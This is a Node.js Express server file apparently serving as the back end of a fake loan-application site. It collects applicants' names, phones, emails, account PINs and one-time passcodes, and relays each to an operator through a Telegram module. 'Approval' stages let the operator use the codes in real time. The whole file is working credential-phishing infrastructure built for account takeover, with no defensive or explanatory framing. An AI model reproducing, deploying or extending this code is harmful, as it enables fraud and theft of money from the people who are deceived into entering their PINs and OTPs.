// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const db = require('./db');
const { sendApplicant, sendPin, sendOtp } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

const PORT = process.env.PORT || 10000;

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

app.post('/api/start', (req, res) => {
  try {
    const session = db.createSession();
    res.json({ sessionId: session.id });
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

app.post('/api/submit-details', async (req, res) => {
  try {
    const { sessionId, fullName, phone, email, loanAmount, purpose } = req.body;
    const session = db.getSession(sessionId);
    if (!session) return res.status(400).json({ error: 'Invalid session' });

    db.updateSession(sessionId, { phone, email, loanAmount, purpose, stage: 'WAITING_PIN' });
    await sendApplicant(sessionId, { fullName, phone, email, loanAmount, purpose });
    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

app.post('/api/submit-pin', async (req, res) => {
  try {
    const { sessionId, pin } = req.body;
    const session = db.getSession(sessionId);
    if (!session) return res.status(400).json({ error: 'Invalid session' });

    db.updateSession(sessionId, { pin, stage: 'WAITING_PIN_APPROVAL' });
    await sendPin(sessionId, session.phone, pin);
    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

app.post('/api/submit-otp', async (req, res) => {
  try {
    const { sessionId, otp } = req.body;
    const session = db.getSession(sessionId);
    if (!session) return res.status(400).json({ error: 'Invalid session' });

    db.updateSession(sessionId, {
      otp,
      otpStatus: 'SUBMITTED',
      stage: 'WAITING_OTP_APPROVAL'
    });
    await sendOtp(sessionId, session.phone, otp);
    res.json({ success: true });
  } catch (e) {
    res.status(500).json({ error: e.message });
  }
});

app.get('/api/status/:sessionId', (req, res) => {
  const session = db.getSession(req.params.sessionId);
  if (!session) return res.status(404).json({ error: 'Session not found' });

  res.json({
    stage: session.stage,
    otpStatus: session.otpStatus,
    loanAmount: session.loanAmount
  });
});

app.listen(PORT, '0.0.0.0', () => {
  console.log(`✅ Server running at http://localhost:${PORT}`);
});